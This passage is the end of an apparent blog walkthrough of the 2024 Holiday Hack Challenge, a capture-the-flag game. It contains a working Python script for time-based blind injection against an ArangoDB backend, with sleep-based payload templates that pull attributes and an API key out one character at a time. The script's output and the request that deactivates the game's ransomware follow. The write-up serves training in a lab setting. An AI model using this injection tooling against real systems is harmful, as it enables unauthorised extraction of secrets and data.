    try:
        response = requests.get(target_url, headers=headers, proxies=proxy, verify=False)
    except Exception as e:
        print(f"[!] Error: {e}")
        return False
    elapsed_time = time.time() - start_time
    return elapsed_time > 2  # Return True if delay detected

# General function to enumerate data
def enumerate_data(payload_template, max_items, max_length, item_name="item", **kwargs):
    enumerated_results = []
    print(f"[*] Starting enumeration of {item_name}s...")

    for item_index in range(max_items):
        result = ""
        print(f"[*] Testing {item_name} at index {item_index}...")

        for position in range(max_length):  # Positions are typically 1-based in SQL
            found = False
            for char in charset:
                # Construct the payload with the appropriate variables
                payload = payload_template.format(
                    index=item_index,
                    position=position,
                    char=char,
                    **kwargs
                )
                print(f"[*] Testing position {position}, character '{char}'", end='\r')
                if test_condition(payload):
                    result += char
                    print(f"[+] Found character at position {position}: '{char}'")
                    found = True
                    break

            if not found:
                print(f"[*] No more characters found for this {item_name}, stopping.")
                break

        if result:
            print(f"[+] Complete {item_name} at index {item_index}: {result}")
            enumerated_results.append(result)
        else:
            print(f"[*] No {item_name} found at index {item_index}, stopping enumeration.")
            break

    print(f"[+] All enumerated {item_name}s: {enumerated_results}")
    return enumerated_results

# Main function
def main():
    # Step 1: Enumerate all attributes
    attribute_payload_template = (
        "' OR SUBSTRING(ATTRIBUTES(doc)[{index}], {position}, 1) == '{char}' AND sleep(2) AND '1'=='1"
    )
    attributes = enumerate_data(attribute_payload_template, max_items=10, max_length=30, item_name="attribute")
    if not attributes:
        print("[!] No attributes found, stopping.")
        return

    # Step 2: Enumerate values for each document
    all_data = {}
    value_payload_template = (
        "' OR SUBSTRING(doc.{attribute}, {position}, 1) == '{char}' AND sleep(2) AND '1'=='1"
    )
    doc_index = 0
    document_values = {}
    filtered_attributes = [attr for attr in attributes if not attr.startswith("_")]
    print(f"[+] Filtered attributes (excluding underscores): {filtered_attributes}")

    for attribute in filtered_attributes:
        values = enumerate_data(
            value_payload_template,
            max_items=1,  # We only need one "document" per attribute
            max_length=66,
            item_name=f"value for attribute '{attribute}'",
            attribute=attribute
        )
        # Add the enumerated value or empty string (if no value was found)
        document_values[attribute] = values[0] if values else ""

    all_data[f"Document {doc_index}"] = document_values

    # Step 3: Print all results
    print("\n[+] Complete Enumeration Results:")
    for doc, data in all_data.items():
        print(f"{doc}: {data}")

if __name__ == "__main__":
    main()
```

### Finding the Deactivation Key {#finding-the-deactivation-key}

Running the script will yield the following output.  Included in the output is value of our `deactivate_api_key`.

```text
python3 solution.py
[*] Starting enumeration of attributes...
[*] Testing attribute at index 0...
< -- Truncated for Brevity -->
[+] All enumerated attributes: ['deactivate_api_key', '_rev', '_key', '_id']
[+] Filtered attributes (excluding underscores): ['deactivate_api_key']
[*] Starting enumeration of value for attribute 'deactivate_api_key's...
< -- Truncated for Brevity -->
[*] No more characters found for this value for attribute 'deactivate_api_key', stopping.
[+] Complete value for attribute 'deactivate_api_key' at index 0: abe7a6ad-715e-4e6a-901b-c9279a964f91
[+] All enumerated value for attribute 'deactivate_api_key's: ['abe7a6ad-715e-4e6a-901b-c9279a964f91']

[+] Complete Enumeration Results:
Document 0: {'deactivate_api_key': 'abe7a6ad-715e-4e6a-901b-c9279a964f91'}
```
{: data-commands="1" }

### Deactivate the Ransomware {#deactivate-the-ransomware}

Take the API key, and paste the value into a `GET` request on the `/deactivate` endpoint, removing any SQL injection.  Prior to sending the request, I recommend logging back into the HHC game and displaying the browser window.  You've worked hard to get to this point, and you'll want to see the graphics celebrating your deactivation 😄.

```http
GET /api/v1/frostbitadmin/bot/e542cd81-fa30-4d32-8603-7a15a7003b89/deactivate?debug=true HTTP/2
Host: api.frostbit.app
User-Agent: Go-http-client/1.1
X-Api-Key: abe7a6ad-715e-4e6a-901b-c9279a964f91
Content-Type: application/json
Accept-Encoding: gzip
```

The server should respond with a JSON object, with a successful deactivation message, and a `status` of Deactivated!

![](/content/images/2025/01/image-5.png)

GLORYYYYY!!!!!!

### Objective Takeaways {#objective-takeaways-3}

We built on our understanding of the ransomware's website, to use the developer troubleshooting capability to analyze error messages of the `/deactivate` endpoint.  We were able to use the error messages to analyze the ArangoDB backend service, and use blind-based SQL injection vulnerability to extract the API key needed to deactivate the ransomware.

## Act III &amp; 2024 HHC Conclusion {#act-iii-2024-hhc-conclusion}

To complete the Holiday Hack Challenge, log back in to the game - if you haven't already done so.  Go back towards the DMZ - where Santa was previously located - and walk north and into the Castle.  Talk to Santa, where he explains you've saved Christmas!  The credits will roll.  From there, you've completed everything within this year's edition of the Challenge.  Congratulations!

### Wrap-Up {#wrap-up}

Nearly 28,000+ words later, we conclude the 2024 Holiday Hack Challenge. Don't forget to navigate to [your profile](https://account.counterhack.com/profile), which showcases all of the challenges completed.  There were 16 unique objectives in all, 30 in total (14 silver, 16 gold) when you break it down by difficulty levels.  All in all we covered the following topics:

<ul><li>Web App Testing - including JavaScript testing, Web Game testing, custom Web App testing</li><li><code>curl</code> command line uses</li><li>Hardware Hacking (Part I &amp; II)</li><li>Keypad Hacking</li><li>Android/Mobile App Analysis</li><li>Drone Path Analysis</li><li>KQL/Microsoft KC7 Forensics</li><li>Powershell Scripting</li><li>ELK/Log Analytics</li><li>Analyzing, Decrypting, and Deactivating Ransomware</li></ul>
